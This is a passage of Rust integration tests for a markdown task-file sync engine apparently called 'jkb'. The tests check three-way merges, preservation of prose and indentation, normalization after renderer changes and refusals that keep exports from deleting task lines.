    assert!(is_blocked(&db, &format!("{uri}#release")));
    // Only the dangling edge went: `fix` no longer waits on the removed task…
    assert!(!is_blocked(&db, &format!("{uri}#fix")));
    assert_eq!(
        status_of(&db, &format!("{uri}#setup")).as_deref(),
        Some("cancelled")
    );
    // …and that is said, not swallowed.
    let warnings = report.warnings();
    assert_eq!(warnings.len(), 1, "{warnings:?}");
    assert_eq!(warnings[0].0, file.as_path());
    assert!(warnings[0].1.contains("needs:^setup"), "{}", warnings[0].1);

    // The token stays in the file, on its line exactly as written, while the task's text stays
    // clean and the reference is parked on the item; the file settles, and the warning is
    // repeated on every sync until the file stops saying it.
    let text = fs::read_to_string(&file).unwrap();
    assert_eq!(text, edited);
    assert_eq!(
        content_for(&db, &format!("{uri}#fix")).as_deref(),
        Some("Fix flaky test")
    );
    assert_eq!(unresolved_needs(&db, &format!("{uri}#fix")), ["setup"]);
    let again = sync(&db, "docs/plan").unwrap();
    assert_eq!(again.count(Outcome::UpToDate), 1);
    assert_eq!(again.warnings().len(), 1);
    assert_eq!(fs::read_to_string(&file).unwrap(), text);

    // Re-adding the target's line brings the dependency back.
    fs::write(
        &file,
        text.replace("## Frontend", "- [ ] Set up CI ^setup\n## Frontend"),
    )
    .unwrap();
    let back = sync(&db, "docs/plan").unwrap();
    assert!(back.warnings().is_empty());
    assert!(is_blocked(&db, &format!("{uri}#fix")));
    assert!(unresolved_needs(&db, &format!("{uri}#fix")).is_empty());
    assert_eq!(
        fs::read_to_string(&file).unwrap(),
        text.replace("## Frontend", "- [ ] Set up CI ^setup\n## Frontend")
    );
}

/// The parked `needs:` of the bound task `uid`.
fn unresolved_needs(db: &Db, uid: &str) -> Vec<String> {
    let uid = uid.to_owned();
    db.read(move |conn| {
        let id = item::id_for_uid(conn, &uid)?.expect("task");
        item::unresolved_needs(conn, id)
    })
    .unwrap()
}

#[test]
fn a_parked_needs_edited_on_disk_is_seen_by_a_three_way_merge() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, "## A\n- [ ] a needs:^ghost ^a\n- [ ] b ^b\n").unwrap();
    let uri = uri_for(&file);
    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    assert_eq!(unresolved_needs(&db, &format!("{uri}#a")), ["ghost"]);

    // Disk changes only `a`'s parked reference while the KB changes `b`: the merge must take the
    // disk's `a`, so its signature has to see the parked reference change.
    kb_set_status(&db, &format!("{uri}#b"), "in_progress");
    fs::write(&file, "## A\n- [ ] a needs:^phantom ^a\n- [ ] b ^b\n").unwrap();
    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(report.count(Outcome::Merged), 1, "{:?}", report.results);
    assert_eq!(unresolved_needs(&db, &format!("{uri}#a")), ["phantom"]);
    assert_eq!(
        status_of(&db, &format!("{uri}#b")).as_deref(),
        Some("in_progress")
    );
    let text = fs::read_to_string(&file).unwrap();
    assert!(text.contains("- [ ] a needs:^phantom ^a"), "{text}");
}

#[test]
fn ambiguous_mixed_indentation_quarantines_with_the_line_named() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, TASKS_MD).unwrap();
    let uri = uri_for(&file);

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();

    // A tab-indented line under a four-space-indented task: child or sibling depends on the tab
    // width. Neither reading is imported; the file is quarantined and left as written.
    let ambiguous = "<!-- notes -->\n## Backend\n- [ ] Set up CI ^setup\n    - [ ] Fix flaky test !p1 needs:^setup ^fix\n\
                     \t- [ ] Ship button ^ship\n";
    fs::write(&file, ambiguous).unwrap();
    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(report.count(Outcome::Quarantined), 1);
    assert_eq!(journal(&db, &uri).unwrap().0, "needs_attention");
    assert!(!has_parent_edge(
        &db,
        &format!("{uri}#fix"),
        &format!("{uri}#ship")
    ));
    assert_eq!(fs::read_to_string(&file).unwrap(), ambiguous);
    let reason = db
        .read({
            let uri = uri.clone();
            move |conn| jkb_core::sync_state::get(conn, &uri)
        })
        .unwrap()
        .and_then(|j| j.parse_error)
        .unwrap();
    assert!(reason.contains("line 5:"), "{reason}");

    // Indenting it the way its parent is indented clears the quarantine with the tree it shows.
    fs::write(
        &file,
        ambiguous.replace("\t- [ ] Ship", "        - [ ] Ship"),
    )
    .unwrap();
    sync(&db, "docs/plan").unwrap();
    assert_eq!(journal(&db, &uri).unwrap().0, "ok");
    assert!(has_parent_edge(
        &db,
        &format!("{uri}#fix"),
        &format!("{uri}#ship")
    ));
}

/// Whether a `parent_of` edge runs from `parent_uri` to `child_uri`.
fn has_parent_edge(db: &Db, parent_uri: &str, child_uri: &str) -> bool {
    let parent_uri = parent_uri.to_owned();
    let child_uri = child_uri.to_owned();
    db.read(move |conn| {
        let (Some(parent), Some(child)) = (
            binding::item_for_uri(conn, &parent_uri)?,
            binding::item_for_uri(conn, &child_uri)?,
        ) else {
            return Ok(false);
        };
        Ok(
            jkb_core::edge::edges_from(conn, parent, jkb_types::EdgeType::ParentOf)?
                .contains(&child),
        )
    })
    .unwrap()
}

#[test]
fn disk_reindent_survives_a_three_way_merge() {
    // Regression: a re-parenting (indentation) edit on disk is a `parent_of` change, which
    // the merge signature must capture — otherwise a both-sides-changed merge silently
    // reverts it (the child's `Sig` looks identical and the edge is taken from `base`).
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, TASKS_MD).unwrap();
    let uri = uri_for(&file);

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();

    // Initially `fix` is a top-level sibling of `setup`, not its child.
    assert!(!has_parent_edge(
        &db,
        &format!("{uri}#setup"),
        &format!("{uri}#fix")
    ));

    // Disk re-indents `fix` under `setup` (a pure `parent_of` change). Independently, the
    // KB edits a *different* task (`ship`) so the reconcile takes the both-changed →
    // three-way merge path rather than a plain import.
    kb_set_status(&db, &format!("{uri}#ship"), "in_progress");
    fs::write(
        &file,
        "<!-- notes -->\n## Backend\n- [ ] Set up CI ^setup\n  - [ ] Fix flaky test !p1 needs:^setup ^fix\n## Frontend\n- [x] Ship button ^ship\n",
    )
    .unwrap();

    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(
        report.count(Outcome::Merged),
        1,
        "expected a three-way merge"
    );

    // The re-parenting landed in the KB…
    assert!(
        has_parent_edge(&db, &format!("{uri}#setup"), &format!("{uri}#fix")),
        "disk re-indent was dropped by the merge"
    );
    // …the disjoint KB edit survived…
    assert_eq!(
        status_of(&db, &format!("{uri}#ship")).as_deref(),
        Some("in_progress")
    );
    // …and the file was not reverted to the flat base — the child stays indented.
    assert!(
        fs::read_to_string(&file)
            .unwrap()
            .contains("  - [ ] Fix flaky test"),
        "file lost its indentation"
    );
}

/// The `memory/sync-export-wins` regression, end to end.
///
/// Prose used to become `text` items whose ids (content hash + occurrence counter) broke on
/// the next edit. An orphaned prose item kept its section namespace alive, `assemble_kb_doc`
/// re-emitted that section's `##` header, and from then on the KB render disagreed with the
/// disk forever — so every disk-only edit was resolved as a both-changed conflict and the
/// stale header was written back over it.
#[test]
fn prose_is_not_an_item_so_a_section_cannot_outlive_the_file() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(
        &file,
        "# Plan\n\nPreamble.\n\n## Alpha\n\n- [ ] first\n  a continuation line\n\n## Beta\n\n- [ ] second\n",
    )
    .unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();

    // Prose never materializes as an item, so it can never orphan.
    let text_items: i64 = db
        .read(|conn| {
            Ok(conn.query_row(
                "SELECT count(*) FROM items WHERE kind = \'text\'",
                [],
                |r| r.get(0),
            )?)
        })
        .unwrap();
    assert_eq!(text_items, 0, "prose must not become items");

    // A settled file re-syncs UpToDate: the KB render reproduces the disk exactly.
    assert_eq!(sync(&db, "docs/plan").unwrap().count(Outcome::UpToDate), 1);

    // Remove Beta's task (it is cancelled + detached, and its namespace survives)…
    let without_task: String = fs::read_to_string(&file)
        .unwrap()
        .lines()
        .filter(|l| !l.contains("second"))
        .collect::<Vec<_>>()
        .join("\n");
    fs::write(&file, format!("{without_task}\n")).unwrap();
    assert_eq!(sync(&db, "docs/plan").unwrap().count(Outcome::Imported), 1);

    // …then remove its now-empty header. It must STAY removed.
    let without_header: String = fs::read_to_string(&file)
        .unwrap()
        .lines()
        .filter(|l| !l.starts_with("## Beta"))
        .collect::<Vec<_>>()
        .join("\n");
    fs::write(&file, format!("{without_header}\n")).unwrap();
    assert_eq!(sync(&db, "docs/plan").unwrap().count(Outcome::Imported), 1);

    for _ in 0..3 {
        assert_eq!(
            sync(&db, "docs/plan").unwrap().count(Outcome::UpToDate),
            1,
            "a settled file must not keep flipping between disk and KB"
        );
        assert!(
            !fs::read_to_string(&file).unwrap().contains("## Beta"),
            "the retired section header came back: {}",
            fs::read_to_string(&file).unwrap()
        );
    }
    // The prose above it survived the whole exercise.
    let text = fs::read_to_string(&file).unwrap();
    assert!(text.contains("Preamble."), "prose was lost: {text}");
    assert!(
        text.contains("  a continuation line"),
        "prose was lost: {text}"
    );
}

/// Deleting a task line and putting it back must RE-ATTACH the same item, not fail on its
/// uid. A removed line is detached rather than deleted, and it keeps its file-derived uid —
/// so a plain insert hit `UNIQUE constraint failed: items.uid` and the whole sync errored.
#[test]
fn re_adding_a_deleted_task_line_reattaches_the_same_item() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(
        &file,
        "## Alpha\n\n- [ ] first ^first\n- [ ] second ^second\n",
    )
    .unwrap();
    let uri = uri_for(&file);

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let before = id_of(&db, &format!("{uri}#second"));

    // Delete the line: the item is cancelled and detached, never destroyed.
    fs::write(&file, "## Alpha\n\n- [ ] first ^first\n").unwrap();
    sync(&db, "docs/plan").unwrap();
    assert_eq!(
        status_of(&db, &format!("{uri}#second")).as_deref(),
        Some("cancelled")
    );

    // Put it back: this must succeed, and resurrect the SAME item.
    fs::write(
        &file,
        "## Alpha\n\n- [ ] first ^first\n- [ ] second ^second\n",
    )
    .unwrap();
    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(report.count(Outcome::Imported), 1, "sync must not fail");
    assert_eq!(
        id_of(&db, &format!("{uri}#second")),
        before,
        "the same item is re-attached, keeping its history and edges"
    );
    assert_eq!(
        status_of(&db, &format!("{uri}#second")).as_deref(),
        Some("open"),
        "and it is live again"
    );
}

/// The item id behind a binding uri (which is also the item uid), for identity assertions.
fn id_of(db: &Db, uid: &str) -> i64 {
    let uid = uid.to_owned();
    db.read(move |conn| item::id_for_uid(conn, &uid))
        .unwrap()
        .expect("item exists")
        .get()
}

/// A three-way merge must not delete content neither side touched. Prose has no identity, so
/// it is taken wholesale from the disk side — omitting it silently stripped every blank line
/// and paragraph out of a merged file (it destroyed a real openspec document).
#[test]
fn a_three_way_merge_keeps_the_files_prose() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(
        &file,
        "# Plan\n\nA paragraph of prose.\n\n## Alpha\n\n- [ ] first ^first\n  the first body\n- [ ] second ^second\n",
    )
    .unwrap();
    let uri = uri_for(&file);

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();

    // Disjoint edits: the disk retitles `first`, the KB completes `second`.
    fs::write(
        &file,
        "# Plan\n\nA paragraph of prose.\n\n## Alpha\n\n- [ ] first RETITLED ^first\n  the first body\n- [ ] second ^second\n",
    )
    .unwrap();
    let second_uri = format!("{uri}#second");
    db.write_txn("cli", move |conn, meta| {
        let id = binding::item_for_uri(conn, &second_uri)?.expect("bound");
        task::set_status(conn, meta, id, jkb_types::TaskStatus::Done)
    })
    .unwrap();

    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(
        report.count(Outcome::Merged),
        1,
        "expected a three-way merge"
    );

    let text = fs::read_to_string(&file).unwrap();
    assert!(
        text.contains("A paragraph of prose."),
        "prose was deleted: {text}"
    );
    assert!(
        text.contains("# Plan"),
        "the title line was deleted: {text}"
    );
    assert!(
        text.contains("  the first body"),
        "a task body was deleted: {text}"
    );
    assert!(
        text.contains("first RETITLED"),
        "the disk edit was lost: {text}"
    );
    assert!(
        text.contains("- [x] second"),
        "the KB edit was lost: {text}"
    );
    // Blank lines survive, so the document still reads the way it was written.
    assert!(
        text.matches("\n\n").count() >= 3,
        "blank lines were stripped: {text:?}"
    );
    // And it settles rather than flip-flopping.
    assert_eq!(sync(&db, "docs/plan").unwrap().count(Outcome::UpToDate), 1);
}

/// Every `##` header wedged into surrounding content — one whose neighbouring line is
/// non-blank, meaning it split an item or its body instead of standing between blocks.
///
/// The shape actually observed was a header sitting between a task line and that task's own
/// indented continuation, so checking only the line *before* (or only the line after) misses
/// it. Both sides must be clear.
fn headers_mid_item(text: &str) -> Vec<&str> {
    let lines: Vec<&str> = text.lines().collect();
    lines
        .iter()
        .enumerate()
        .filter(|(i, l)| {
            l.starts_with("## ")
                && ((*i > 0 && !lines[i - 1].trim().is_empty())
                    || lines.get(i + 1).is_some_and(|n| !n.trim().is_empty()))
        })
        .map(|(_, l)| *l)
        .collect()
}

/// Document order is the layout, not three drifting integer sequences.
///
/// Section order used to come from `namespaces.metadata.position`, item order from
/// `placements.position`, and prose from its own ordinal — written at different times, and
/// mixed across up to three different parses by a merge. The numbers stopped describing one
/// document and a `##` header rendered into the middle of an item (twice, on a real file).
/// These are the two paths that produced it: an export rendered purely from KB state, and a
/// three-way merge.
#[test]
fn document_order_survives_kb_side_changes_and_merges() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    let source = "# Plan\n\nIntro prose.\n\n## Alpha\n\n- [ ] first ^first\n  the first body\n  a second body line\n- [ ] second ^second\n\n## Beta\n\nSection prose.\n\n- [ ] third ^third\n  the third body\n";
    fs::write(&file, source).unwrap();
    let uri = uri_for(&file);

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    assert_eq!(
        fs::read_to_string(&file).unwrap(),
        source,
        "byte-exact import"
    );

    // 1. A KB-side status change forces an EXPORT: the file is rendered from KB state alone,
    //    which is where section/item ordinals used to be read from different writes.
    db.write_txn("cli", {
        let u = format!("{uri}#second");
        move |conn, meta| {
            let id = binding::item_for_uri(conn, &u)?.expect("bound");
            task::set_status(conn, meta, id, jkb_types::TaskStatus::Done)
        }
    })
    .unwrap();
    assert_eq!(sync(&db, "docs/plan").unwrap().count(Outcome::Exported), 1);
    let exported = fs::read_to_string(&file).unwrap();
    assert_eq!(
        exported,
        source.replace("- [ ] second ^second", "- [x] second ^second"),
        "an export must reproduce the file exactly but for the changed checkbox"
    );
    assert!(headers_mid_item(&exported).is_empty());

    // 2. Re-homing an item KB-side changes its `placements.position` — the ordinal the old
    //    render trusted. Document order must be unaffected.
    db.write_txn("cli", {
        let u = format!("{uri}#first");
        move |conn, meta| {
            let id = binding::item_for_uri(conn, &u)?.expect("bound");
            let beta = ns::ensure(conn, meta, "docs/plan/tasks-md/beta")?;
            jkb_core::placement::set_primary(conn, meta, id, beta, 99)
        }
    })
    .unwrap();
    sync(&db, "docs/plan").unwrap();
    let after_move = fs::read_to_string(&file).unwrap();
    assert!(headers_mid_item(&after_move).is_empty(), "{after_move}");
    assert!(
        after_move.contains("Intro prose."),
        "prose lost: {after_move}"
    );
    assert!(
        after_move.contains("Section prose."),
        "prose lost: {after_move}"
    );
    assert!(
        after_move.contains("  the first body"),
        "a task body was lost: {after_move}"
    );

    // 3. A three-way merge draws items from different parses; the layout must still be one
    //    coherent document.
    let disk: String = after_move.replace("- [ ] first", "- [ ] first RETITLED");
    fs::write(&file, &disk).unwrap();
    db.write_txn("cli", {
        let u = format!("{uri}#third");
        move |conn, meta| {
            let id = binding::item_for_uri(conn, &u)?.expect("bound");
            task::set_status(conn, meta, id, jkb_types::TaskStatus::Done)
        }
    })
    .unwrap();
    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(
        report.count(Outcome::Merged),
        1,
        "expected a three-way merge, got {:?}",
        report.results.iter().map(|r| r.outcome).collect::<Vec<_>>()
    );

    let merged = fs::read_to_string(&file).unwrap();
    assert!(
        headers_mid_item(&merged).is_empty(),
        "merge misplaced a header: {merged}"
    );
    assert!(
        merged.contains("first RETITLED"),
        "disk edit lost: {merged}"
    );
    assert!(merged.contains("- [x] third"), "KB edit lost: {merged}");
    assert!(merged.contains("Intro prose."), "prose lost: {merged}");
    assert!(merged.contains("Section prose."), "prose lost: {merged}");
    assert!(merged.contains("  the third body"), "body lost: {merged}");
    assert_eq!(
        merged.matches("## ").count(),
        2,
        "sections duplicated or dropped"
    );
    // And it settles.
    assert_eq!(sync(&db, "docs/plan").unwrap().count(Outcome::UpToDate), 1);
}

/// A change to how a file is *rendered* must not read as a change to what it *contains*.
///
/// Direction used to be decided on raw byte hashes, where the KB side is whatever today's
/// serializer renders. Any change to the renderer therefore moved every file's bytes while
/// no item moved, manufacturing a phantom KB edit across a whole mount at once: with the
/// disk unchanged the phantom won and exported over real work, and where the disk had also
/// moved it produced conflicts that were not conflicts.
///
/// Simulated here the way it actually happens — the stored base is bytes an older serializer
/// wrote (non-canonical for today's), while the KB's content is untouched.
#[test]
fn a_renderer_change_is_not_mistaken_for_a_content_change() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    // The renderer emits modifiers in a canonical order (priority, due, tags, ...), so the
    // same document written with them in another order is byte-different but identical in
    // substance — the shape a serializer upgrade leaves behind.
    fs::write(
        &file,
        "## Alpha\n\n- [ ] first !p1 #size=small ^first\n- [ ] second ^second\n",
    )
    .unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();

    // Rewrite the journal's base to bytes that are semantically identical but not what
    // today's serializer renders — exactly the state a serializer upgrade leaves behind.
    let uri = uri_for(&file);
    let stale = "## Alpha\n\n- [ ] first #size=small !p1 ^first\n- [ ] second ^second\n";
    db.write_txn("t", {
        let uri = uri.clone();
        move |conn, meta| {
            let hash = jkb_core::blob::hash_bytes(stale.as_bytes());
            jkb_core::blob::store(conn, &hash, stale.as_bytes(), None)?;
            jkb_core::sync_state::upsert(
                conn,
                meta,
                &jkb_core::sync_state::SyncStateWrite {
                    uri: &uri,
                    serializer: "tasks",
                    status: "ok",
                    last_synced_hash: Some(&hash),
                    base_blob_hash: Some(&hash),
                    parse_error: None,
                    quarantine_blob_hash: None,
                    document: None,
                },
            )
        }
    })
    .unwrap();

    // Neither side changed in substance. The skew is settled once, and the document is
    // untouched — only the stale base is brought up to today's canonical rendering.
    let before = fs::read_to_string(&file).unwrap();
    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(
        report.count(Outcome::Normalized),
        1,
        "a renderer-only difference must normalize, not import/export/conflict, got {:?}",
        report.results.iter().map(|r| r.outcome).collect::<Vec<_>>()
    );
    assert_eq!(
        fs::read_to_string(&file).unwrap(),
        before,
        "the file was already canonical, so normalizing must not touch it"
    );
    // Self-healing: having settled once, the byte fast path hits again.
    assert_eq!(sync(&db, "docs/plan").unwrap().count(Outcome::UpToDate), 1);

    // And with the DISK also edited, the one real change wins outright instead of colliding
    // with the phantom and producing a conflict.
    fs::write(
        &file,
        "## Alpha\n\n- [ ] first RETITLED !p1 #size=small ^first\n- [ ] second ^second\n",
    )
    .unwrap();
    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(
        report.count(Outcome::Imported),
        1,
        "the disk's real edit must simply win, got {:?}",
        report.results.iter().map(|r| r.outcome).collect::<Vec<_>>()
    );
    assert_eq!(report.conflicts().len(), 0);
    assert!(fs::read_to_string(&file)
        .unwrap()
        .contains("first RETITLED"));
}

/// Normalizing rewrites the FILE when its bytes are not today's canonical rendering, so the
/// skew a serializer upgrade leaves behind is settled once instead of being re-derived on
/// every future sync. The document must be unchanged — only its formatting.
#[test]
fn a_non_canonical_file_is_normalized_once_then_fast_paths() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    // Canonical modifier order is priority, due, tags. Written the other way round, this is
    // the same document rendered differently.
    let non_canonical = "## Alpha\n\n- [ ] first #size=small !p1 ^first\n";
    fs::write(&file, non_canonical).unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    // The first sight of a file imports it, which already writes the canonical form back.
    sync(&db, "docs/plan").unwrap();
    let canonical = fs::read_to_string(&file).unwrap();
    assert!(
        canonical.contains("!p1 #size=small"),
        "import normalizes: {canonical}"
    );

    // Put the non-canonical bytes back on disk *and* in the journal, which is the state an
    // upgraded serializer leaves: both sides agree, neither matches today's rendering.
    fs::write(&file, non_canonical).unwrap();
    let uri = uri_for(&file);
    db.write_txn("t", {
        let uri = uri.clone();
        move |conn, meta| {
            let hash = jkb_core::blob::hash_bytes(non_canonical.as_bytes());
            jkb_core::blob::store(conn, &hash, non_canonical.as_bytes(), None)?;
            jkb_core::sync_state::upsert(
                conn,
                meta,
                &jkb_core::sync_state::SyncStateWrite {
                    uri: &uri,
                    serializer: "tasks",
                    status: "ok",
                    last_synced_hash: Some(&hash),
                    base_blob_hash: Some(&hash),
                    parse_error: None,
                    quarantine_blob_hash: None,
                    document: None,
                },
            )
        }
    })
    .unwrap();

    // One normalize: the file is rewritten to the canonical form, same document.
    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(
        report.count(Outcome::Normalized),
        1,
        "got {:?}",
        report.results.iter().map(|r| r.outcome).collect::<Vec<_>>()
    );
    assert_eq!(fs::read_to_string(&file).unwrap(), canonical);
    // The task itself is untouched — normalizing is formatting, never content.
    assert_eq!(
        status_of(&db, &format!("{uri}#first")).as_deref(),
        Some("open")
    );

    // Settled: no further writes, and the byte fast path hits from here on.
    for _ in 0..3 {
        assert_eq!(sync(&db, "docs/plan").unwrap().count(Outcome::UpToDate), 1);
        assert_eq!(fs::read_to_string(&file).unwrap(), canonical);
    }
}

/// Two `tasks` files in one directory both sync, each keeping its own document (design D39.4).
///
/// This is the case that used to be **refused**. `namespace_for` derived a file's namespace
/// from its containing directory and dropped the filename, so siblings shared the `layout`
/// that `render` treats as the sole authority on document order — and syncing a directory
/// holding `tasks.md` beside any other markdown file exported the *same* rendered bytes over
/// both. Real damage, not hypothetical: 30 files collapsed onto 10 documents and 62 lost every
/// markdown header.
///
/// Seven guards over eight review passes tried to keep answering "whose layout is this?".
/// Giving each file its own namespace means there is nothing to answer.
#[test]
fn two_tasks_files_in_one_directory_each_keep_their_own_document() {
    let dir = real_tempdir();
    let tasks = dir.path().join("tasks.md");
    let design = dir.path().join("design.md");
    fs::write(&tasks, "## Plan\n\n- [ ] ship it !p1\n").unwrap();
    fs::write(&design, "## Notes\n\n- [ ] think about it !p2\n").unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);

    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(report.count(Outcome::Created), 2, "both files sync");

    // Each document is intact and distinct — the collapse, asserted absent.
    let tasks_text = fs::read_to_string(&tasks).unwrap();
    assert!(
        tasks_text.starts_with("## Plan\n\n- [ ] ship it !p1 ^ship-it-"),
        "tasks.md must keep its own section and item: {tasks_text}"
    );
    assert!(
        fs::read_to_string(&design).unwrap().contains("## Notes"),
        "design.md must keep its own header, not tasks.md's"
    );
    assert!(
        !fs::read_to_string(&design).unwrap().contains("ship it"),
        "design.md must not have been given tasks.md's items"
    );

    // Each file has its own namespace, named after it.
    for name in ["tasks.md", "design.md"] {
        let path = format!("docs/plan/{name}");
        assert!(
            db.read(move |conn| ns::get(conn, &path)).unwrap().is_some(),
            "{name} must own a namespace"
        );
    }

    // And a second run is a no-op, so nothing about this is oscillating.
    let again = sync(&db, "docs/plan").unwrap();
    assert_eq!(again.count(Outcome::UpToDate), 2);
}

/// Deleting a sibling must never overwrite the survivor with the dead file's content.
///
/// This is the pass-3/4/8 regression — the same failure found three times, each time with the
/// guard moved to a different condition. It is now unreachable by construction rather than by
/// a guard, and is asserted directly so a future change to `namespace_for` fails here.
#[test]
fn deleting_a_sibling_never_overwrites_the_survivor() {
    let dir = real_tempdir();
    let tasks = dir.path().join("tasks.md");
    let design = dir.path().join("design.md");
    fs::write(&tasks, "## Plan\n\n- [ ] ship it !p1\n").unwrap();
    fs::write(&design, "## Design\n\n- [ ] decide the shape !p2\n").unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();

    // The documented recovery procedure from the old collision refusal: delete one of them.
    fs::remove_file(&design).unwrap();
    sync(&db, "docs/plan").unwrap();

    let survivor = fs::read_to_string(&tasks).unwrap();
    assert!(
        survivor.contains("## Plan") && survivor.contains("ship it"),
        "the survivor must keep its own document: {survivor}"
    );
    assert!(
        !survivor.contains("## Design") && !survivor.contains("decide the shape"),
        "the survivor must NOT be given the deleted sibling's content: {survivor}"
    );
}

/// A legacy journal row — structure still in the namespace tree, `document` NULL — is populated
/// once from the file's own base blob, and the run after that is an ordinary no-op (D45.6).
#[test]
fn a_legacy_journal_row_is_populated_once_from_its_own_base() {
    let dir = real_tempdir();
    let tasks = dir.path().join("tasks.md");
    fs::write(&tasks, "## Plan\n\nSome prose.\n\n- [ ] ship it !p1\n").unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let settled = fs::read_to_string(&tasks).unwrap();

    // Rewind to the pre-D45 shape: the journal knows the hashes but not the structure.
    db.write_txn("t", |conn, _m| {
        conn.execute("UPDATE sync_state SET document = NULL", [])?;
        Ok(())
    })
    .unwrap();

    // The file must be untouched, and the structure must come back.
    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(
        report.count(Outcome::Refused),
        0,
        "a legacy row must repopulate, not refuse"
    );
    assert_eq!(
        fs::read_to_string(&tasks).unwrap(),
        settled,
        "populating structure must not rewrite the file"
    );

    let doc: Option<String> = db
        .read(|conn| Ok(conn.query_row("SELECT document FROM sync_state", [], |r| r.get(0))?))
        .unwrap();
    let doc = doc.expect("document populated");
    assert!(doc.contains("Some prose."), "prose recovered: {doc}");
    assert!(doc.contains("## Plan"), "header recovered: {doc}");

    assert_eq!(sync(&db, "docs/plan").unwrap().count(Outcome::UpToDate), 1);
}

/// Renaming a file's namespace must not let the next sync strip the file (D45.4).
///
/// `jkb ns mv` — and one click of the VS Code Rename button — used to make the structure
/// unreachable, after which the export arm wrote a structureless render over the file. Structure
/// now lives on the journal row, keyed by the file's uri, so the namespace tree cannot reach it.
#[test]
fn renaming_a_files_namespace_does_not_strip_the_file() {
    let dir = real_tempdir();
    let tasks = dir.path().join("tasks.md");
    fs::write(
        &tasks,
        "## Plan\n\nProse that must survive.\n\n- [ ] ship it !p1\n",
    )
    .unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let before = fs::read_to_string(&tasks).unwrap();

    // Move the file's whole namespace out from under it, the way `jkb ns mv` does.
    db.write_txn("t", |conn, meta| {
        ns::move_subtree(conn, meta, "docs/plan/tasks.md", "docs/elsewhere")?;
        Ok(())
    })
    .unwrap();

    sync(&db, "docs/plan").unwrap();
    assert_eq!(
        fs::read_to_string(&tasks).unwrap(),
        before,
        "the file must be byte-identical after its namespace was renamed away"
    );
}

/// An export must refuse rather than delete the lines of items that are still bound (D45.5).
///
/// `assemble_kb_doc` skips a bound item with no primary placement, and the export arm then
/// writes that render over the file — so `jkb undo` after a re-home silently deletes task lines.
#[test]
fn an_export_refuses_when_a_bound_items_line_would_vanish() {
    let dir = real_tempdir();
    let tasks = dir.path().join("tasks.md");
    fs::write(&tasks, "## Plan\n\n- [ ] keep me !p1\n- [ ] and me !p2\n").unwrap();

    let db = Db::open_in_memory().unwrap();
    mount_tasks(&db, dir.path(), ConflictPolicy::Manual);
    sync(&db, "docs/plan").unwrap();
    let before = fs::read_to_string(&tasks).unwrap();

    // Strip one bound item's primary placement — exactly what `jkb undo` after a re-home leaves
    // behind — and make a KB-side change so an export is attempted.
    db.write_txn("t", |conn, _m| {
        let victim: i64 = conn.query_row(
            "SELECT i.id FROM items i JOIN bindings b ON b.item_id = i.id
              WHERE i.content LIKE '%keep me%'",
            [],
            |r| r.get(0),
        )?;
        conn.execute(
            "DELETE FROM placements WHERE item_id = ?1 AND role = 'primary'",
            [victim],
        )?;
        conn.execute(
            "UPDATE items SET status = 'done' WHERE content LIKE '%and me%'",
            [],
        )?;
        Ok(())
    })
    .unwrap();

    let report = sync(&db, "docs/plan").unwrap();
    assert_eq!(
        report.count(Outcome::Refused),
        1,
        "the export must refuse, not silently drop a line"
    );
    assert_eq!(
        fs::read_to_string(&tasks).unwrap(),
        before,
        "a refusal writes nothing at all"
    );
    let (_, reason) = report.refused()[0];
    assert!(
        reason.contains("missing from the assembled document"),
        "the refusal must say why: {reason}"
    );
}

/// A legitimate KB-only edit still exports — the guard must not block the ordinary path.
#[test]
fn a_kb_only_status_change_still_exports() {
    let dir = real_tempdir();
    let tasks = dir.path().join("tasks.md");
    fs::write(&tasks, "## Plan\n\n- [ ] ship it !p1\n").unwrap();

